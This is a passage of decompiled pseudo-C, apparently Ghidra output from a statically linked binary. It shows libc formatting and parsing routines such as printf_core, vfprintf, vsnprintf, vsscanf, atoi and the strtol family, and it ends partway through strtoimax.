                pauVar31 = local_168;
                iVar15 = (uint)local_170;
              }
              else {
                pauVar38 = local_168;
                if (uVar9 != 0) goto LAB_0010a85c;
                *(undefined8 *)(puVar24 + lVar11 + -8) = 0x10a932;
                __fwritex(&DAT_0011517f,1,puVar41);
                auVar49._4_4_ = _UNK_00115414;
                auVar49._0_4_ = _DAT_00115410;
                auVar49._8_4_ = _UNK_00115418;
                auVar49._12_4_ = _UNK_0011541c;
                iVar15 = (int)local_170;
                uVar9 = *puVar41 & 0x20;
                pauVar31 = local_168;
              }
              goto LAB_00109ce5;
            }
            if (iVar15 == 0 && local_118._0_4_ == 0) {
              local_f8 = (char *)((ulong)local_f8._4_4_ << 0x20);
              pauVar38 = (undefined1 (*) [16])((long)puVar4 - (long)pauVar38);
            }
            else {
LAB_0010a85c:
              pauVar38 = (undefined1 (*) [16])((long)puVar4 - (long)pauVar38);
            }
          }
          puVar13 = puVar13 + 1;
          uVar9 = (uint)local_f8 - (int)pauVar38;
          uVar37 = (ulong)uVar9;
        } while ((puVar13 < local_130) && (-1 < (int)uVar9));
        local_f8 = (char *)CONCAT44(local_f8._4_4_,uVar9);
        uVar8 = (uint)local_128;
      }
      puVar13 = local_e0;
      iVar15 = (uint)local_f8 + 0x12;
      if (0x12 < iVar15) {
        local_f8 = (char *)CONCAT44(local_f8._4_4_,uVar8);
        *(undefined8 *)(puVar24 + lVar11 + -8) = 0x109d76;
        pad_part_0(puVar13,0x30,iVar15,0x12);
        uVar8 = (uint)local_f8;
      }
      puVar13 = local_e0;
      pcVar44 = local_160;
      if ((*local_e0 & 0x20) == 0) {
        local_f8 = (char *)CONCAT44(local_f8._4_4_,uVar8);
        lVar28 = 2 - (long)local_160;
        *(undefined8 *)(puVar24 + lVar11 + -8) = 0x10b76b;
        __fwritex(pcVar44,acStack_8a + lVar28,puVar13);
        uVar8 = (uint)local_f8;
      }
    }
LAB_00109d8d:
    puVar13 = local_e0;
    if ((((local_ec ^ 0x2000) & 0x12000) == 0) && (local_158._0_1_ == '\0')) {
      uVar37 = (ulong)local_148 & 0xffffffff;
      local_ec = uVar8;
      *(undefined8 *)(puVar24 + lVar11 + -8) = 0x109dce;
      pad_part_0(puVar13,0x20,uVar8,uVar37);
      uVar8 = local_ec;
    }
    puVar24 = local_140;
    uVar9 = (uint)local_148;
    if ((int)(uint)local_148 < (int)uVar8) {
      uVar9 = uVar8;
    }
    goto LAB_00108cf6;
  default:
    pbVar40 = local_71 + (1 - (long)pcVar44);
    if ((long)pbVar40 <= (long)(int)(uint)local_f8) {
      local_128 = (uint *)&DAT_0011514b;
      uVar16 = (uint)local_f8;
      goto LAB_00109420;
    }
    goto LAB_0010a422;
  case 0x43:
    if (local_b8 == (byte *)0x0) goto LAB_0010a161;
    local_a0 = SUB84(local_b8,0);
    uVar30 = 0xffffffffffffffff;
    local_9c = 0;
    local_118._0_8_ = &local_a0;
    local_f8 = (char *)CONCAT44(local_f8._4_4_,0xffffffff);
    local_b8 = (byte *)&local_a0;
LAB_0010a1bc:
    uVar42 = 0;
    local_130 = (uint *)CONCAT44(local_130._4_4_,uVar8);
    pwVar23 = (wchar_t *)local_118._0_8_;
    local_128 = puVar41;
    do {
      wVar2 = *pwVar23;
      if (wVar2 == L'\0') break;
      *(undefined8 *)(puVar24 + -8) = 0x10a1ec;
      iVar15 = wctomb(local_98,wVar2);
      if (iVar15 < 0) goto LAB_00109035;
      if (uVar30 - uVar42 < (ulong)(long)iVar15) break;
      uVar30 = (ulong)(int)(uint)local_f8;
      uVar42 = uVar42 + (long)iVar15;
      pwVar23 = pwVar23 + 1;
    } while (uVar42 < uVar30);
    puVar13 = local_e0;
    uVar37 = (ulong)local_130 & 0xffffffff;
    if (0x7fffffff < uVar42) goto LAB_00108f9e;
    uVar9 = (uint)uVar42;
    cVar20 = (int)(uint)local_130 <= (int)uVar9;
    if ((local_ec & 0x12000) == 0 && !(bool)cVar20) {
      uVar37 = (ulong)local_130 & 0xffffffff;
      local_f8 = (char *)CONCAT44(local_f8._4_4_,(uint)local_130);
      local_128 = (uint *)CONCAT44(local_128._4_4_,uVar9);
      *(undefined8 *)(puVar24 + -8) = 0x10a7ee;
      pad_part_0(puVar13,0x20,uVar37,uVar42 & 0xffffffff);
      in_ST0 = lVar46;
      uVar9 = (uint)local_128;
      uVar8 = (uint)local_f8;
      if (uVar42 == 0) goto LAB_0010a4a1;
      cVar20 = false;
      uVar8 = (uint)local_f8;
    }
    else {
      uVar8 = (uint)local_130;
      puVar41 = local_128;
      if (uVar42 == 0) goto LAB_0010a456;
    }
    puVar13 = local_e0;
    local_f8 = local_98;
    pwVar23 = (wchar_t *)local_118._0_8_;
    local_128 = (uint *)CONCAT44(local_128._4_4_,uVar8);
    uVar37 = 0;
    local_118[0] = cVar20;
    local_130 = (uint *)CONCAT44(local_130._4_4_,uVar9);
    do {
      pcVar44 = local_f8;
      wVar2 = *pwVar23;
      if (wVar2 == L'\0') break;
      *(undefined8 *)(puVar24 + -8) = 0x10a2b7;
      iVar15 = wctomb(pcVar44,wVar2);
      pcVar44 = local_f8;
      uVar37 = uVar37 + (long)iVar15;
      if (uVar42 < uVar37) break;
      pwVar23 = pwVar23 + 1;
      if ((*puVar13 & 0x20) == 0) {
        *(undefined8 *)(puVar24 + -8) = 0x10a2df;
        __fwritex(pcVar44,(long)iVar15,puVar13);
      }
    } while (uVar37 < uVar42);
    uVar37 = (ulong)local_128 & 0xffffffff;
    cVar20 = local_118[0];
    puVar41 = local_130;
LAB_0010a456:
    puVar13 = local_e0;
    uVar8 = (uint)uVar37;
    uVar9 = (uint)puVar41;
    in_ST0 = lVar46;
    if ((((local_ec ^ 0x2000) & 0x12000) == 0) && (cVar20 == '\0')) {
      local_f8 = (char *)CONCAT44(local_f8._4_4_,uVar9);
      local_ec = uVar8;
      *(undefined8 *)(puVar24 + -8) = 0x10a494;
      pad_part_0(puVar13,0x20,uVar37 & 0xffffffff,(ulong)puVar41 & 0xffffffff);
      in_ST0 = lVar46;
      uVar9 = (uint)local_f8;
      uVar8 = local_ec;
    }
    goto LAB_0010a4a1;
  case 0x53:
    uVar30 = (ulong)(int)(uint)local_f8;
    local_118._0_8_ = local_b8;
    if (uVar30 != 0) goto LAB_0010a1bc;
    cVar20 = uVar8 == 0;
    if (((uVar17 & 0x12000) != 0) || ((bool)cVar20)) goto LAB_0010a456;
    local_ec = uVar8;
    *(undefined8 *)(puVar24 + -8) = 0x10b7d7;
    pad_part_0(puVar13,0x20,uVar37 & 0xffffffff,0);
    in_ST0 = lVar46;
    uVar8 = local_ec;
LAB_0010a4a1:
    if ((int)uVar9 <= (int)uVar8) {
      uVar9 = uVar8;
    }
LAB_00108cf6:
    puVar25 = puVar24;
    param_2 = local_d8;
    if ((int)local_e8 < (int)uVar9) goto LAB_00108f9e;
    goto LAB_00108c60;
  case 0x58:
  case 0x78:
    if (local_b8 != (byte *)0x0) {
      bVar29 = (byte)iVar15 & 0x20;
      uVar16 = uVar17 & 8;
      goto LAB_00109e11;
    }
LAB_0010a095:
    local_128 = (uint *)&DAT_0011514b;
    pbVar22 = local_71 + 1;
    break;
  case 99:
LAB_0010a161:
    local_71[0] = (byte)local_b8;
    uVar16 = 1;
    pcVar44 = (char *)local_71;
    pbVar40 = (byte *)0x1;
    local_ec = uVar17 & 0xfffeffff;
    local_f8 = (char *)CONCAT44(local_f8._4_4_,1);
    local_128 = (uint *)&DAT_0011514b;
    goto LAB_00109420;
  case 100:
  case 0x69:
    if (-1 < (long)local_b8) {
      if ((uVar17 & 0x800) == 0) {
        if ((uVar17 & 1) == 0) {
          local_128 = (uint *)&DAT_0011514b;
        }
        else {
          iVar7 = 1;
          local_128 = (uint *)&DAT_0011514d;
        }
      }
      else {
        iVar7 = 1;
        local_128 = (uint *)&DAT_0011514c;
      }
      goto LAB_00109f24;
    }
    pbVar40 = (byte *)-(long)local_b8;
    pbVar22 = local_71 + 1;
    iVar7 = 1;
    local_128 = (uint *)&DAT_0011514b;
    bVar45 = local_b8 != (byte *)0xfffffffffffffff7;
    local_b8 = pbVar40;
    if ((byte *)0x8 < pbVar40 && bVar45) goto LAB_00109f2e;
    goto LAB_00109fac;
  case 0x6d:
    local_118._0_4_ = uVar8;
    *(undefined8 *)(puVar24 + -8) = 0x10a13b;
    piVar10 = __errno_location();
    iVar15 = *piVar10;
    *(undefined8 *)(puVar24 + -8) = 0x10a142;
    pcVar44 = strerror(iVar15);
    uVar8 = local_118._0_4_;
    goto LAB_0010a0c7;
  case 0x6e:
    param_2 = local_d8;
    in_ST0 = lVar46;
    if (uVar16 < 8) {
                    /* WARNING: Could not recover jumptable at 0x00109fd3. Too many branches */
                    /* WARNING: Treating indirect jump as call */
      uVar37 = (*(code *)((long)&DAT_001156e8 + (long)(int)(&DAT_001156e8)[uVar42]))();
      return uVar37;
    }
    goto LAB_00108c60;
  case 0x6f:
    pbVar22 = local_71 + 1;
    for (pbVar40 = local_b8; pbVar40 != (byte *)0x0; pbVar40 = (byte *)((ulong)pbVar40 >> 3)) {
      pbVar22 = pbVar22 + -1;
      *pbVar22 = ((byte)pbVar40 & 7) + 0x30;
    }
    if (((uVar17 & 8) != 0) &&
       (lVar11 = (long)(local_71 + 1) - (long)pbVar22, (int)(uint)local_f8 <= lVar11)) {
      local_f8 = (char *)CONCAT44(local_f8._4_4_,(int)lVar11 + 1);
      local_128 = (uint *)&DAT_0011514b;
      break;
    }
LAB_00109e43:
    local_128 = (uint *)&DAT_0011514b;
    break;
  case 0x70:
    bVar29 = 0x20;
    uVar16 = 8;
    iVar15 = 0x78;
    uVar9 = 0x10;
    if (0xf < (uint)local_f8) {
      uVar9 = (uint)local_f8;
    }
    local_ec = uVar17 | 8;
    local_f8 = (char *)CONCAT44(local_f8._4_4_,uVar9);
    if (local_b8 == (byte *)0x0) goto LAB_0010a095;
LAB_00109e11:
    pbVar22 = local_71 + 1;
    pbVar40 = local_b8;
    do {
      pbVar22 = pbVar22 + -1;
      uVar9 = (uint)pbVar40;
      pbVar40 = (byte *)((ulong)pbVar40 >> 4);
      *pbVar22 = xdigits[uVar9 & 0xf] | bVar29;
    } while (pbVar40 != (byte *)0x0);
    if (uVar16 == 0) goto LAB_00109e43;
    local_128 = (uint *)(&DAT_0011514b + (iVar15 >> 4));
    iVar7 = 2;
    break;
  case 0x73:
    pcVar44 = (char *)local_b8;
    if (local_b8 == (byte *)0x0) {
      pcVar44 = "(null)";
    }
LAB_0010a0c7:
    if ((int)(uint)local_f8 < 0) {
      local_f8 = (char *)CONCAT44(local_f8._4_4_,uVar8);
      *(undefined8 *)(puVar24 + -8) = 0x10a592;
      sVar26 = strnlen(pcVar44,0x7fffffff);
      pbVar40 = (byte *)pcVar44 + sVar26;
      uVar8 = (uint)local_f8;
      if (*pbVar40 != 0) goto LAB_00108f9e;
    }
    else {
      sVar26 = (size_t)(int)(uint)local_f8;
      local_118._0_4_ = uVar8;
      *(undefined8 *)(puVar24 + -8) = 0x10a0eb;
      sVar26 = strnlen(pcVar44,sVar26);
      pbVar40 = (byte *)pcVar44 + sVar26;
      uVar8 = local_118._0_4_;
    }
    pbVar40 = pbVar40 + -(long)pcVar44;
    uVar16 = (uint)sVar26;
    local_ec = local_ec & 0xfffeffff;
    if ((long)(int)uVar16 < (long)pbVar40) {
LAB_0010a422:
      uVar16 = (uint)pbVar40;
      local_f8 = (char *)CONCAT44(local_f8._4_4_,uVar16);
      local_128 = (uint *)&DAT_0011514b;
    }
    else {
      local_f8 = (char *)CONCAT44(local_f8._4_4_,uVar16);
      local_128 = (uint *)&DAT_0011514b;
    }
    goto LAB_00109420;
  case 0x75:
    local_128 = (uint *)&DAT_0011514b;
LAB_00109f24:
    if (local_b8 < (byte *)0xa) {
      pbVar22 = local_71 + 1;
      pbVar40 = local_b8;
      if (local_b8 != (byte *)0x0) goto LAB_00109fac;
      break;
    }
LAB_00109f2e:
    pbVar22 = local_71 + 1;
    pbVar19 = local_b8;
    do {
      pbVar22 = pbVar22 + -1;
      pbVar40 = (byte *)((ulong)pbVar19 / 10);
      *pbVar22 = (char)pbVar19 + (char)pbVar40 * -10 + 0x30;
      bVar45 = (byte *)0x63 < pbVar19;
      pbVar19 = pbVar40;
    } while (bVar45);
LAB_00109fac:
    pbVar22[-1] = (char)pbVar40 + 0x30;
    pbVar22 = pbVar22 + -1;
  }
  pcVar44 = (char *)(local_71 + 1);
  if (((int)(uint)local_f8 < 0) && ((local_118._0_10_ & 1) != 0)) goto LAB_00108f9e;
  uVar9 = local_ec & 0xfffeffff;
  if (local_118._0_4_ == 0) {
    uVar9 = local_ec;
  }
  local_ec = uVar9;
  if (((uint)local_f8 == 0) && (local_b8 == (byte *)0x0)) {
    local_f8 = (char *)CONCAT44(local_f8._4_4_,iVar7);
    pbVar40 = (byte *)0x0;
    uVar16 = 0;
  }
  else {
    pbVar40 = (byte *)pcVar44 + -(long)pbVar22;
    pbVar19 = pbVar40 + (local_b8 == (byte *)0x0);
    if ((long)(pbVar40 + (local_b8 == (byte *)0x0)) < (long)(int)(uint)local_f8) {
      pbVar19 = (byte *)(long)(int)(uint)local_f8;
    }
    uVar16 = (uint)pbVar19;
    if ((long)(int)(uint)pbVar19 < (long)pbVar40) {
      uVar16 = (uint)pbVar40;
    }
    if (0x7fffffff - iVar7 < (int)uVar16) goto LAB_00108f9e;
    local_f8 = (char *)CONCAT44(local_f8._4_4_,uVar16 + iVar7);
    pcVar44 = (char *)pbVar22;
  }
LAB_00109420:
  puVar13 = local_e0;
  uVar9 = (uint)local_f8;
  if ((int)(uint)local_f8 <= (int)uVar8) {
    uVar9 = uVar8;
  }
  if ((int)local_e8 < (int)uVar9) goto LAB_00108f9e;
  if ((local_ec & 0x12000) == 0) {
    if ((int)(uint)local_f8 < (int)uVar8) {
      local_138 = (uint *)CONCAT44(local_138._4_4_,uVar16);
      local_130 = (uint *)CONCAT44(local_130._4_4_,uVar8);
      local_118._0_4_ = iVar7;
      local_e8 = pbVar40;
      *(undefined8 *)(puVar24 + -8) = 0x109487;
      pad_part_0(puVar13,0x20,uVar9);
      bVar29 = (byte)*puVar13;
      pbVar40 = local_e8;
      uVar16 = (uint)local_138;
      iVar7 = local_118._0_4_;
      uVar8 = (uint)local_130;
    }
    else {
      bVar29 = (byte)*local_e0;
    }
    if ((bVar29 & 0x20) == 0) {
LAB_0010a3d1:
      puVar41 = local_e0;
      puVar13 = local_128;
      local_130 = (uint *)CONCAT44(local_130._4_4_,uVar16);
      local_118._0_4_ = uVar8;
      local_e8 = pbVar40;
      *(undefined8 *)(puVar24 + -8) = 0x10a3fc;
      __fwritex(puVar13,(long)iVar7,puVar41);
      pbVar40 = local_e8;
      uVar16 = (uint)local_130;
      uVar8 = local_118._0_4_;
      goto LAB_0010a35c;
    }
    param_2 = local_d8;
    in_ST0 = lVar46;
    if ((int)uVar16 <= (int)pbVar40) goto LAB_00108c60;
    bVar45 = (int)uVar8 <= (int)(uint)local_f8;
  }
  else {
    if ((*local_e0 & 0x20) == 0) goto LAB_0010a3d1;
LAB_0010a35c:
    puVar13 = local_e0;
    bVar45 = (int)uVar8 <= (int)(uint)local_f8;
    if ((((local_ec ^ 0x10000) & 0x12000) == 0) && (!bVar45)) {
      local_118._0_4_ = uVar16;
      local_e8 = pbVar40;
      *(undefined8 *)(puVar24 + -8) = 0x10a3a2;
      pad_part_0(puVar13,0x30,uVar9);
      pbVar40 = local_e8;
      uVar16 = local_118._0_4_;
    }
    if ((int)uVar16 <= (int)pbVar40) goto LAB_001094e4;
  }
  puVar13 = local_e0;
  local_e8 = pbVar40;
  *(undefined8 *)(puVar24 + -8) = 0x1094dd;
  pad_part_0(puVar13,0x30,uVar16,(ulong)pbVar40 & 0xffffffff);
  pbVar40 = local_e8;
LAB_001094e4:
  puVar13 = local_e0;
  if ((*local_e0 & 0x20) == 0) {
    *(undefined8 *)(puVar24 + -8) = 0x109502;
    __fwritex(pcVar44,pbVar40,puVar13);
  }
  puVar13 = local_e0;
  param_2 = local_d8;
  in_ST0 = lVar46;
  if ((((local_ec ^ 0x2000) & 0x12000) == 0) && (param_2 = local_d8, !bVar45)) {
    uVar37 = (ulong)local_f8 & 0xffffffff;
    *(undefined8 *)(puVar24 + -8) = 0x109540;
    pad_part_0(puVar13,0x20,uVar9,uVar37);
    param_2 = local_d8;
    in_ST0 = lVar46;
  }
  goto LAB_00108c60;
LAB_00108fb0:
  pbVar22 = pbVar22 + 1;
  bVar29 = *pbVar22;
  iVar15 = (int)(char)bVar29;
  uVar37 = (ulong)(uint)(iVar6 + iVar7 * 10);
  if (9 < iVar15 - 0x30U) goto joined_r0x00108e94;
  goto LAB_00108f50;
LAB_00108f9e:
  *(undefined8 *)(puVar25 + -8) = 0x108fa3;
  piVar10 = __errno_location();
  *piVar10 = 0x4b;
  puVar24 = puVar25;
  goto LAB_00109035;
  while( true ) {
    *(undefined8 *)(puVar24 + -8) = 0x1093d2;
    pop_arg(lVar11,iVar15,puVar13);
    lVar34 = lVar34 + 1;
    puVar13 = extraout_RDX;
    if (lVar34 == 10) break;
LAB_001093c1:
    lVar11 = lVar11 + 0x10;
    iVar15 = *(int *)(lVar28 + lVar34 * 4);
    if (iVar15 == 0) goto LAB_0010a9ce;
  }
  goto LAB_001093e0;
LAB_0010902a:
  *(undefined8 *)(puVar24 + -8) = 0x10902f;
  piVar10 = __errno_location();
  *piVar10 = 0x16;
LAB_00109035:
  local_d0 = 0xffffffff;
  goto LAB_0010903f;
  while (lVar34 = lVar34 + 1, lVar34 != 10) {
LAB_0010a9ce:
    if (*(int *)(local_120 + lVar34 * 4) != 0) goto LAB_0010902a;
  }
LAB_001093e0:
  local_d0 = 1;
LAB_0010903f:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return (ulong)local_d0;
  }
                    /* WARNING: Subroutine does not return */
  *(undefined8 *)(puVar24 + -8) = 0x10b989;
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: vfprintf @ 0010b9a0
// ---------------------------------------------------------

int vfprintf(FILE *__s,char *__format,__gnuc_va_list __arg)

{
  uint uVar1;
  char *pcVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  long in_FS_OFFSET;
  undefined8 local_180;
  undefined8 uStack_178;
  undefined8 local_170;
  undefined1 local_168 [16];
  undefined1 local_158 [16];
  undefined8 local_148;
  undefined1 local_138 [160];
  char local_98 [88];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  local_168 = (undefined1  [16])0x0;
  local_148 = 0;
  local_158 = (undefined1  [16])0x0;
                    /* WARNING: Load size is inaccurate */
  local_180 = *__arg;
  uStack_178 = *(undefined8 *)((long)__arg + 8);
  local_170 = *(undefined8 *)((long)__arg + 0x10);
  iVar3 = printf_core(0,__format,&local_180,local_138,local_168);
  if (iVar3 < 0) {
    iVar3 = -1;
    goto LAB_0010ba8a;
  }
  iVar4 = 0;
  if (-1 < *(int *)((long)&__s->_lock + 4)) {
    iVar4 = __lockfile(__s);
  }
  uVar1 = __s->_flags;
  __s->_flags = uVar1 & 0xffffffdf;
  if (__s->_markers == (_IO_marker *)0x0) {
    pcVar2 = __s->_IO_save_end;
    __s->_markers = (_IO_marker *)0x50;
    __s->_IO_buf_base = (char *)0x0;
    iVar3 = -1;
    __s->_IO_save_end = local_98;
    __s->_IO_write_base = (char *)0x0;
    __s->_IO_write_ptr = (char *)0x0;
    iVar5 = __towrite(__s);
    if (iVar5 == 0) {
      iVar3 = printf_core(__s,__format,&local_180,local_138,local_168);
    }
    if (pcVar2 != (char *)0x0) {
      (*(code *)__s->_IO_save_base)(__s,0,0);
      __s->_IO_save_end = pcVar2;
      __s->_markers = (_IO_marker *)0x0;
      __s->_IO_buf_base = (char *)0x0;
      if (__s->_IO_write_ptr == (char *)0x0) {
        iVar3 = -1;
      }
      __s->_IO_write_base = (char *)0x0;
      __s->_IO_write_ptr = (char *)0x0;
    }
  }
  else {
    if (__s->_IO_write_base == (char *)0x0) {
      iVar3 = -1;
      iVar5 = __towrite(__s);
      if (iVar5 != 0) goto LAB_0010ba6d;
    }
    iVar3 = printf_core(__s,__format,&local_180,local_138,local_168);
  }
LAB_0010ba6d:
  if ((__s->_flags & 0x20U) != 0) {
    iVar3 = -1;
  }
  __s->_flags = __s->_flags | uVar1 & 0x20;
  if (iVar4 != 0) {
    __unlockfile(__s);
  }
LAB_0010ba8a:
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return iVar3;
}


// ---------------------------------------------------------
// Function: sn_write @ 0010bba0
// ---------------------------------------------------------

ulong sn_write(long param_1,void *param_2,ulong param_3)

{
  long *plVar1;
  ulong __n;
  ulong __n_00;
  undefined1 *__dest;
  
  plVar1 = *(long **)(param_1 + 0x98);
  __n = plVar1[1];
  __dest = (undefined1 *)*plVar1;
  __n_00 = *(long *)(param_1 + 0x28) - (long)*(void **)(param_1 + 0x38);
  if (__n < __n_00) {
    __n_00 = __n;
  }
  if (__n_00 == 0) {
    if (param_3 <= __n) {
      __n = param_3;
    }
  }
  else {
    memcpy(__dest,*(void **)(param_1 + 0x38),__n_00);
    __n = plVar1[1] - __n_00;
    __dest = (undefined1 *)(*plVar1 + __n_00);
    plVar1[1] = __n;
    if (param_3 <= __n) {
      __n = param_3;
    }
    *plVar1 = (long)__dest;
  }
  if (__n != 0) {
    memcpy(__dest,param_2,__n);
    plVar1[1] = plVar1[1] - __n;
    __dest = (undefined1 *)(*plVar1 + __n);
    *plVar1 = (long)__dest;
  }
  *__dest = 0;
  *(undefined8 *)(param_1 + 0x38) = *(undefined8 *)(param_1 + 0x58);
  *(undefined8 *)(param_1 + 0x28) = *(undefined8 *)(param_1 + 0x58);
  return param_3;
}


// ---------------------------------------------------------
// Function: vsnprintf @ 0010bc70
// ---------------------------------------------------------

int vsnprintf(char *__s,size_t __maxlen,char *__format,__gnuc_va_list __arg)

{
  int iVar1;
  long lVar2;
  FILE *pFVar3;
  long in_FS_OFFSET;
  char *local_118;
  long local_110;
  FILE local_108;
  char local_12;
  char local_11;
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  local_118 = &local_11;
  if (__maxlen != 0) {
    local_118 = __s;
  }
  local_110 = __maxlen - (__maxlen != 0);
  *local_118 = '\0';
  pFVar3 = &local_108;
  for (lVar2 = 0x1d; lVar2 != 0; lVar2 = lVar2 + -1) {
    *(undefined8 *)pFVar3 = 0;
    pFVar3 = (FILE *)&pFVar3->_IO_read_ptr;
  }
  local_108._IO_save_base = (char *)sn_write;
  local_108._IO_save_end = &local_12;
  local_108._140_8_ = DAT_001154b8;
  local_108.__pad1 = &local_118;
  iVar1 = vfprintf(&local_108,__format,__arg);
  if (local_10 == *(long *)(in_FS_OFFSET + 0x28)) {
    return iVar1;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: string_read @ 0010bd30
// ---------------------------------------------------------

size_t string_read(long param_1,void *param_2,ulong param_3)

{
  void *__s;
  void *pvVar1;
  size_t __n;
  void *pvVar2;
  
  __n = param_3 + 0x100;
  __s = *(void **)(param_1 + 0x98);
  pvVar1 = memchr(__s,0,__n);
  pvVar2 = (void *)((long)__s + __n);
  if (pvVar1 != (void *)0x0) {
    __n = (long)pvVar1 - (long)__s;
    pvVar2 = pvVar1;
  }
  if (param_3 < __n) {
    __n = param_3;
  }
  memcpy(param_2,__s,__n);
  *(size_t *)(param_1 + 8) = (long)__s + __n;
  *(void **)(param_1 + 0x10) = pvVar2;
  *(void **)(param_1 + 0x98) = pvVar2;
  return __n;
}


// ---------------------------------------------------------
// Function: vsscanf @ 0010bdb0
// ---------------------------------------------------------

int vsscanf(char *__s,char *__format,__gnuc_va_list __arg)

{
  int iVar1;
  long lVar2;
  FILE *pFVar3;
  long in_FS_OFFSET;
  FILE FStack_f8;
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  pFVar3 = &FStack_f8;
  for (lVar2 = 0x1d; lVar2 != 0; lVar2 = lVar2 + -1) {
    *(undefined8 *)pFVar3 = 0;
    pFVar3 = (FILE *)((long)pFVar3 + 8);
  }
  FStack_f8._IO_buf_end = (char *)string_read;
  FStack_f8._lock._4_4_ = 0xffffffff;
  FStack_f8._IO_save_end = __s;
  FStack_f8.__pad1 = __s;
  iVar1 = vfscanf(&FStack_f8,__format,__arg);
  if (local_10 == *(long *)(in_FS_OFFSET + 0x28)) {
    return iVar1;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: atoi @ 0010be40
// ---------------------------------------------------------

int atoi(char *__nptr)

{
  char *pcVar1;
  char cVar2;
  bool bVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  
  for (; (cVar2 = *__nptr, (int)cVar2 - 9U < 5 || (cVar2 == ' ')); __nptr = __nptr + 1) {
  }
  if (cVar2 == '+') {
    iVar4 = (int)__nptr[1];
    if (9 < iVar4 - 0x30U) {
      return 0;
    }
    __nptr = __nptr + 1;
    bVar3 = false;
  }
  else if (cVar2 == '-') {
    iVar4 = (int)__nptr[1];
    if (9 < iVar4 - 0x30U) {
      return 0;
    }
    __nptr = __nptr + 1;
    bVar3 = true;
  }
  else {
    iVar4 = (int)*__nptr;
    bVar3 = false;
    if (9 < iVar4 - 0x30U) {
      return 0;
    }
  }
  iVar6 = 0;
  do {
    iVar5 = iVar6;
    pcVar1 = __nptr + 1;
    __nptr = __nptr + 1;
    iVar7 = (int)(char)((char)iVar4 + -0x30);
    iVar6 = iVar5 * 10 - iVar7;
    iVar4 = (int)*pcVar1;
  } while ((int)*pcVar1 - 0x30U < 10);
  if (!bVar3) {
    iVar6 = iVar7 + iVar5 * -10;
  }
  return iVar6;
}


// ---------------------------------------------------------
// Function: strtoull @ 0010bf30
// ---------------------------------------------------------

ulonglong strtoull(char *__nptr,char **__endptr,int __base)

{
  ulonglong uVar1;
  long in_FS_OFFSET;
  undefined1 auStack_118 [8];
  char *local_110;
  undefined8 uStack_108;
  char *local_c0;
  long local_50;
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  uStack_108 = DAT_001154b8;
  local_110 = __nptr;
  local_c0 = __nptr;
  __shlim(auStack_118,0);
  uVar1 = __intscan(auStack_118,__base,1,0xffffffffffffffff);
  if (__endptr != (char **)0x0) {
    *__endptr = __nptr + (long)(local_110 + (local_50 - (long)local_c0));
  }
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar1;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: strtoll @ 0010bfe0
// ---------------------------------------------------------

longlong strtoll(char *__nptr,char **__endptr,int __base)

{
  longlong lVar1;
  long in_FS_OFFSET;
  undefined1 auStack_118 [8];
  char *local_110;
  undefined8 uStack_108;
  char *local_c0;
  long local_50;
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  uStack_108 = DAT_001154b8;
  local_110 = __nptr;
  local_c0 = __nptr;
  __shlim(auStack_118,0);
  lVar1 = __intscan(auStack_118,__base,1,0x8000000000000000);
  if (__endptr != (char **)0x0) {
    *__endptr = __nptr + (long)(local_110 + (local_50 - (long)local_c0));
  }
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return lVar1;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: strtoul @ 0010c090
// ---------------------------------------------------------

ulong strtoul(char *__nptr,char **__endptr,int __base)

{
  ulong uVar1;
  long in_FS_OFFSET;
  undefined1 auStack_118 [8];
  char *local_110;
  undefined8 uStack_108;
  char *local_c0;
  long local_50;
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  uStack_108 = DAT_001154b8;
  local_110 = __nptr;
  local_c0 = __nptr;
  __shlim(auStack_118,0);
  uVar1 = __intscan(auStack_118,__base,1,0xffffffffffffffff);
  if (__endptr != (char **)0x0) {
    *__endptr = __nptr + (long)(local_110 + (local_50 - (long)local_c0));
  }
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar1;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: strtol @ 0010c140
// ---------------------------------------------------------

long strtol(char *__nptr,char **__endptr,int __base)

{
  long lVar1;
  long in_FS_OFFSET;
  undefined1 auStack_118 [8];
  char *local_110;
  undefined8 uStack_108;
  char *local_c0;
  long local_50;
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  uStack_108 = DAT_001154b8;
  local_110 = __nptr;
  local_c0 = __nptr;
  __shlim(auStack_118,0);
  lVar1 = __intscan(auStack_118,__base,1,0x8000000000000000);
  if (__endptr != (char **)0x0) {
    *__endptr = __nptr + (long)(local_110 + (local_50 - (long)local_c0));
  }
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return lVar1;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: strtoimax @ 0010c1f0
// ---------------------------------------------------------

longlong strtoimax(char *__nptr,char **__endptr,int __base)

{
  longlong lVar1;
  long in_FS_OFFSET;
  undefined1 auStack_118 [8];
  char *pcStack_110;
  undefined8 uStack_108;
  char *pcStack_c0;
  long lStack_50;
  long lStack_30;
  
  lStack_30 = *(long *)(in_FS_OFFSET + 0x28);
  uStack_108 = DAT_001154b8;
  pcStack_110 = __nptr;
  pcStack_c0 = __nptr;
  __shlim(auStack_118,0);
  lVar1 = __intscan(auStack_118,__base,1,0x8000000000000000);
